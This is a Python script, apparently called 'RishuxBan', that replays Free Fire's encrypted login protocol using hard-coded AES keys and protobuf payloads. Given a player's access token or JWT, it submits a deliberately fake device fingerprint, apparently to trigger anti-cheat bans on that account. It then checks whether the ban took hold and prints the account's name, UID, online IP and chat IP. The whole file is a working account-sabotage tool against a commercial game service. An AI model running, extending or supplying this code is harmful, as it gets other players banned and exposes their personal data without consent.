#!/usr/bin/env python3
import sys
import time
import json
import base64
import random
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
import urllib3
from datetime import datetime

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

AES_KEY = b'4>!?DMF*4U+:T$.4'
AES_IV  = b'tru1*eN!tIC.b}j~'
CLIENT_VERSION = "1.135.3"
RELEASE_VERSION = "OB56"
REGION_DEFAULT = "IND"
GETLOGIN_HOST_IND = "client.ind.freefiremobile.com"
GETLOGIN_HOST_OTHER = "clientbp.ggpolarbear.com"
MAJOR_LOGIN_URL = "https://loginbp.ppmainecoonghj.com/MajorLogin"
INSPECT_URL = "https://100067.connect.garena.com/oauth/token/inspect"

FIELD_94 = "KqsHT5MBY79p5BkHU7gXnLO87Dnz2DCdyFER7oFJSwOmfsO3zITK/+eGJM47v9GpPcyWg/jWyaRFNaZEYntv66Fc2Z3HCaCUDjfSIjgpB1XCUrdC"

FIELD_108_HEX = (
    "474752450101010071020000b71a36d81e6c85948ec6d11e28c3c95d2cc7b43d33face8e41"
    "6473efe9adb8801e96e4c9a4f6bb2ade2e535afca479cad8d5eb3847b4bbf6b43dde8389"
    "00f3e34874c12603ffbe82b5c8a542aad4900986c4a9c87c8d5beeedacc3ff8ec5a8ea69"
    "a255ef8b4b960acf83bb15750798d9ea59f601bf0a13e7f2724ce926ad3b5db819978e56"
    "e12b2fa8a0966828fe242c62417e287fbe4501148b064a25e47fcb34566f656a732d3290"
    "80a35ff3cf4428699b4d7deaccd2b65a1291fea201e7f14a97ec298c424e45c6655d39f7"
    "8de51bc0b8e62c771bb604ebcab4223536a87c08d368fe8c9a3fb3f3a6f41724a0935ca0"
    "c9a1205be59444197cc269a7a440aa11978a3b0b7cab25795350e721386938c0d9e63b83"
    "0db73a77be5df80a2c9cb4f2f6efac24d86f4c404df729cf985e09e1d4df7e24fcd5003e"
    "8e79367d8e16630b36a2485fae2d42df8b828b573df4b9ed3a1af671e8de6add92041fa6"
    "7a4f7f1ce2c7a1409f9c0e69183c49c4c722806c9822ffd022d4ac4a9b0dd5708c3250"
    "02a05726f96297e8f1e32cce4a3f8bf7b56cb17d02d1e62b2047ffac74adbb7f5cafb118"
    "108b7538a6561b8f87594f5480c9561e7a594cd8f4cb1b8abaa198ee175c7a28e7658d67"
    "fea0c782a1c281d4c7b5a61511d3f80007bda0e61319ced80a150e99dde76be294751198"
    "cb7e065d4a54ddfbc6783d339689a3fedeb3d7ecda364780ed44e9cba0acd48d85e5210c"
    "b7f4cf44ea585def989d43897481a2271fa4f13296bf2944afd810cce29e0bfba569a299"
    "4991e9d9dd0f3ddc34484a3bff4bcdc8ef58e971eb207836ace8d4ae137717792938206e"
    "a07d3f534583cb4b69dfe30d025ece5bf8afb4797628513800098aff10a4a382ae521c38"
    "84149ae45e1d0b977a7b2676ce31eb627033a8a64fd9469e1b6ccadbd9"
)


def write_varint(value):
    out = []
    while value > 127:
        out.append((value & 0x7F) | 0x80)
        value >>= 7
    out.append(value)
    return bytes(out)


def write_varint_field(field_num, value):
    return write_varint((field_num << 3) | 0) + write_varint(value)


def write_string_field(field_num, value):
    b = value.encode("utf-8")
    return write_varint((field_num << 3) | 2) + write_varint(len(b)) + b


def write_bytes_field(field_num, value):
    return write_varint((field_num << 3) | 2) + write_varint(len(value)) + value


def assemble_proto(fields):
    data = bytearray()
    for k, v in fields.items():
        if isinstance(v, bool):
            data.extend(write_varint_field(k, 1 if v else 0))
        elif isinstance(v, int):
            data.extend(write_varint_field(k, v))
        elif isinstance(v, str):
            data.extend(write_string_field(k, v))
        elif isinstance(v, bytes):
            data.extend(write_bytes_field(k, v))
    return bytes(data)


def read_varint(data, offset):
    result, shift = 0, 0
    while True:
        byte = data[offset]
        offset += 1
        result |= (byte & 0x7F) << shift
        if not (byte & 0x80):
            break
        shift += 7
    return result, offset


def parse_proto(data):
    result, offset = {}, 0
    while offset < len(data):
        try:
            tag, offset = read_varint(data, offset)
        except Exception:
            break
        field_num, wire_type = tag >> 3, tag & 7
        try:
            if wire_type == 0:
                result[field_num], offset = read_varint(data, offset)
            elif wire_type == 2:
                length, offset = read_varint(data, offset)
                val = data[offset:offset + length]
                offset += length
                try:
                    result[field_num] = val.decode("utf-8")
                except Exception:
                    result[field_num] = val.hex()
            else:
                break
        except Exception:
            break
    return result


def aes_encrypt(plain):
    return AES.new(AES_KEY, AES.MODE_CBC, AES_IV).encrypt(pad(plain, AES.block_size))


def random_open_id():
    return "".join(random.choices("0123456789abcdef", k=32))


def inspect_access_token(session, token):
    try:
        resp = session.get(INSPECT_URL, params={"token": token}, timeout=20)
        if resp.status_code != 200:
            print(f"   Inspect HTTP {resp.status_code}: {resp.text[:200]}")
            return None
        data = resp.json()
        d = data.get("data", data)
        return {
            "uid": d.get("uid"),
            "open_id": d.get("open_id"),
            "platform": d.get("main_active_platform") or d.get("platform") or 4,
            "raw": data,
        }
    except Exception as e:
        print(f"   Inspect failed: {e}")
        return None


def build_major_login_payload(access_token, open_id, region, platform=4):
    return {
        3: time.strftime("%Y-%m-%d %H:%M:%S"),
        4: "free fire",
        5: 1,
        7: CLIENT_VERSION,
        8: "Android OS 13 / API-33 (TP1A.220624.014/00WW_3_39R)",
        9: "Handheld",
        10: "45412",
        11: "WIFI",
        12: 1280,
        13: 720,
        14: "360",
        15: "ARM64 FP ASIMD AES | 2352 | 8",
        16: 5460,
        17: "Mali-G610",
        18: "OpenGL ES 3.2 v1.g18p0-01eac0.b33b817028390e264da1d545106aea44",
        19: "Google|5ac7e8a5-a5d9-4fd7-92d9-4e7a63e49874",
        20: "45.43.32.136",
        21: "en",
        22: open_id,
        23: str(platform),
        24: "Handheld",
        25: "Nokia Nokia G10",
        26: region.upper(),
        29: access_token,
        30: 1,
        41: "45412",
        42: "WIFI",
        57: "7428b253defc164018c604a1ebbfebdf",
        60: 28294,
        61: 25314,
        62: 2268,
        64: 25442,
        65: 28294,
        66: 25442,
        67: 28294,
        70: platform,
        73: 1,
        74: "/data/app/~~-mErar03--5K0DUxMgnYfg==/com.garena.game.ffi-sfX3lzLuop7lL8lN15uj4Q==/lib/arm64",
        76: 3,
        77: "c36f629f511d029e451d306176defc22|/data/app/~~-mErar03--5K0DUxMgnYfg==/com.garena.game.ffi-sfX3lzLuop7lL8lN15uj4Q==/base.apk",
        78: 3,
        79: 2,
        81: "64",
        83: "2019121492",
        85: 3,
        86: "OpenGLES2",
        87: 8191,
        88: 4,
        92: 3394,
        93: "android",
        94: FIELD_94.encode("utf-8"),
        95: 2000000,
        96: '{"cur_rate":[30,45,60],"support_etc2":false}',
        97: 1,
        98: 1,
        99: str(platform),
        100: str(platform),
        102: b"",
        104: 33603,
        105: 1,
        106: "https://dl.cdn.freefiremobile.com/live/ABHotUpdates/"
             "|https://dl-core.cdn.freefiremobile.com/live/ABHotUpdates/"
             "|6a424c8e961f5b2ca2bb70259b5a2685",
        107: "1.4ef81b4991eb0446",
        108: bytes.fromhex(FIELD_108_HEX),
    }


def send_major_login(session, access_token, open_id, region, platform=4):
    plain = assemble_proto(build_major_login_payload(access_token, open_id, region, platform))
    encrypted = aes_encrypt(plain)
    headers = {
        "Host": "loginbp.ppmainecoonghj.com",
        "User-Agent": "UnityPlayer/2018.4.12f1 (UnityWebRequest/1.0, libcurl/8.5.0-DEV)",
        "Accept": "*/*",
        "Accept-Encoding": "deflate, gzip",
        "X-GA-SV": str(int(time.time())),
        "Authorization": "Bearer",
        "X-GA": "v1 1",
        "ReleaseVersion": RELEASE_VERSION,
        "Content-Type": "application/x-www-form-urlencoded",
        "X-Unity-Version": "2018.4.12f1",
        "Content-Length": str(len(encrypted)),
    }
    resp = session.post(MAJOR_LOGIN_URL, data=encrypted, headers=headers, timeout=30, verify=False)
    if resp.status_code != 200:
        raise Exception(f"MajorLogin HTTP {resp.status_code}: {resp.text[:200]}")
    PROTOBUF_OFFSET = 64
    if len(resp.content) <= PROTOBUF_OFFSET:
        raise Exception(f"MajorLogin response too short: {resp.content.hex()}")
    return parse_proto(resp.content[PROTOBUF_OFFSET:])


def build_getlogindata_payload(token, open_id, region, platform=4):
    now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    return {
        3: now,
        4: "free fire",
        5: 1,
        7: CLIENT_VERSION,
        8: "0000000000000000",
        9: "02:00:00:00:00:00",
        10: "00000",
        11: "NONE",
        12: 9999,
        13: 9999,
        14: "9999",
        15: "FakeCPU | 0 | 0",
        16: 0,
        17: "FakeGPU X000",
        18: "OpenGL ES 0.0",
        19: "FakeBrand|00000000-0000-0000-0000-000000000000",
        20: "0.0.0.0",
        21: "xx",
        22: open_id,
        23: str(platform),
        24: "FakeHandheld",
        25: "FakeDeviceModel",
        26: region.upper(),
        29: token,
        30: 1,
        41: "00000",
        42: "NONE",
        57: "00000000000000000000000000000000",
        60: 0, 61: 0, 62: 0, 64: 0, 65: 0, 66: 0, 67: 0, 73: 0,
        74: "/data/app/com.garena.game.ffi-FAKE====================/lib/arm64",
        76: 0,
        77: "00000000000000000000000000000000|/data/app/com.garena.game.ffi-FAKE====================/base.apk",
        78: 0, 79: 0, 81: "00", 83: "0000000000",
        85: 0, 86: "OpenGLES0", 87: 0, 88: 0,
        90: "FakeCity", 91: "XX", 92: 0, 93: "invalid", 94: "",
        95: 0, 96: '{"cur_rate":null,"support_etc2":false}',
        97: 0, 98: 0,
        99: "0",
        100: str(platform),
        102: b"",
        104: 0, 105: 0,
        106: "https://invalid.invalid/|https://invalid.invalid/|00000000000000000000000000000000",
        107: "0.0000000000000000",
        108: bytes.fromhex(FIELD_108_HEX),
    }


def send_getlogindata(session, token, open_id, region, platform=4):
    plain = assemble_proto(build_getlogindata_payload(token, open_id, region, platform))
    encrypted = aes_encrypt(plain)
    host = GETLOGIN_HOST_IND if region.upper() == "IND" else GETLOGIN_HOST_OTHER
    url = f"https://{host}/GetLoginData"
    headers = {
        "Host": host,
        "User-Agent": "UnityPlayer/2022.3.47f1 (UnityWebRequest/1.0, libcurl/8.5.0-DEV)",
        "Accept": "*/*",
        "Accept-Encoding": "deflate, gzip",
        "Authorization": f"Bearer {token}",
        "X-GA": "v1 1",
        "ReleaseVersion": RELEASE_VERSION,
        "Content-Type": "application/octet-stream",
        "X-Unity-Version": "2022.3.47f1",
    }
    resp = session.post(url, headers=headers, data=encrypted, verify=False, timeout=30)
    return resp.status_code, resp.content


def detect_ban(status, content, parsed):
    if status in (401, 403):
        return True, f"HTTP {status} - token rejected / banned"
    if status == 200:
        if not content or len(content) < 10:
            return True, "Empty GetLoginData response"
        if isinstance(parsed, dict):
            if not parsed.get(1) and not parsed.get(4):
                return True, "No account_uid / account_name in response"
        return False, "Account appears active"
    return True, f"HTTP {status} - unknown / banned"


def run_access_flow(session, token, open_id, region, platforms):
    tried = []
    for platform in platforms:
        jwt = None
        try:
            login = send_major_login(session, token, open_id, region, platform)
            jwt_raw = login.get(8)
            if isinstance(jwt_raw, bytes):
                jwt_raw = jwt_raw.decode("utf-8", errors="ignore")
            if jwt_raw and str(jwt_raw).startswith("eyJ"):
                jwt = jwt_raw
        except Exception:
            pass

        token_for_login = jwt if jwt else token
        try:
            status, content = send_getlogindata(session, token_for_login, open_id, region, platform)
        except Exception as e:
            tried.append({"platform": platform, "error": str(e)})
            continue

        print(f"   platform={platform} MajorLogin={'JWT' if jwt else 'none'} GetLoginData={status} ({len(content)}B)")

        if status == 200 and content and len(content) > 10:
            parsed = parse_proto(content)
            if parsed.get(1) or parsed.get(4):
                banned, reason = detect_ban(status, content, parsed)
                return {
                    "success": True,
                    "platform": platform,
                    "token_type": "access",
                    "banned": banned,
                    "reason": reason,
                    "http_status": status,
                    "parsed": parsed,
                    "tried": tried + [{"platform": platform, "status": status, "ok": True}],
                }

        tried.append({"platform": platform, "status": status})

    return {
        "success": False,
        "token_type": "access",
        "reason": "all platforms failed",
        "tried": tried,
    }


def run_jwt_flow(session, token, open_id, region, platforms):
    tried = []
    for platform in platforms:
        try:
            status, content = send_getlogindata(session, token, open_id, region, platform)
        except Exception as e:
            tried.append({"platform": platform, "error": str(e)})
            continue

        print(f"   platform={platform} GetLoginData={status} ({len(content)}B)")

        if status == 200 and content and len(content) > 10:
            parsed = parse_proto(content)
            if parsed.get(1) or parsed.get(4):
                banned, reason = detect_ban(status, content, parsed)
                return {
                    "success": True,
                    "platform": platform,
                    "token_type": "jwt",
                    "open_id": open_id,
                    "banned": banned,
                    "reason": reason,
                    "http_status": status,
                    "parsed": parsed,
                    "tried": tried + [{"platform": platform, "status": status, "ok": True}],
                }

        tried.append({"platform": platform, "status": status})

    return {
        "success": False,
        "token_type": "jwt",
        "open_id": open_id,
        "reason": "all platforms failed",
        "tried": tried,
    }


def main():
    print("=" * 60)
    print("  RishuxBan")
    print("=" * 60)
    print()
    print("Token Type:")
    print("  [1] Access Token To Ban")
    print("  [2] JWT    To Ban")
    print()

    choice = input("Select [1/2]: ").strip()
    if choice not in ("1", "2"):
        print("Invalid selection.")
        return

    session = requests.Session()
    session.verify = False

    if choice == "1":
        token = input("Enter Access Token: ").strip()
        if not token:
            print("Token cannot be empty.")
            return
        print("\nInspecting access token...")
        info = inspect_access_token(session, token)
        if not info or not info.get("open_id"):
            print("   Inspect failed - cannot proceed")
            return
        open_id = info["open_id"]
        preferred = int(info.get("platform") or 4)
        print(f"   UID:       {info.get('uid')}")
        print(f"   Open ID:   {open_id}")
        print(f"   Platform:  {preferred}")
        region = input(f"Region (default {REGION_DEFAULT}): ").strip() or REGION_DEFAULT
        platforms = [preferred] + [p for p in range(1, 10) if p != preferred]
        print(f"\nPlatform order: {platforms}")
        result = run_access_flow(session, token, open_id, region, platforms)
    else:
        token = input("Enter JWT: ").strip()
        if not token:
            print("Token cannot be empty.")
            return
        open_id = random_open_id()
        print(f"\n   Random Open ID: {open_id}")
        region = input(f"Region (default {REGION_DEFAULT}): ").strip() or REGION_DEFAULT
        platforms = list(range(1, 10))
        print(f"\nPlatform order: {platforms}")
        result = run_jwt_flow(session, token, open_id, region, platforms)

    print("\n" + "=" * 60)
    print("  RESULT")
    print("=" * 60)

    if result.get("success"):
        status_str = "BANNED" if result.get("banned") else "ACTIVE"
    else:
        tried = result.get("tried", [])
        statuses = [t.get("status") for t in tried if t.get("status")]
        if any(s in (401, 403) for s in statuses):
            status_str = "BANNED"
        else:
            status_str = "UNKNOWN / FAILED"

    print(f"   Status     : {status_str}")
    print(f"   Reason     : {result.get('reason', 'N/A')}")
    if result.get("platform") is not None:
        print(f"   Platform   : {result['platform']}")
    if result.get("open_id"):
        print(f"   Open ID    : {result['open_id']}")
    print(f"   Tried      : {[t.get('platform') for t in result.get('tried', [])]}")

    parsed = result.get("parsed", {})
    if parsed:
        print(f"   Account UID: {parsed.get(1, 'N/A')}")
        print(f"   Region     : {parsed.get(3, 'N/A')}")
        print(f"   Name       : {parsed.get(4, 'N/A')}")
        print(f"   Online IP  : {parsed.get(14, 'N/A')}")
        print(f"   Chat IP    : {parsed.get(32, 'N/A')}")

    try:
        with open("ban_results.json", "a") as f:
            f.write(json.dumps(result) + "\n")
        print("\nSaved to ban_results.json")
    except Exception:
        pass

    print("\nDone.")


if __name__ == "__main__":
    main()
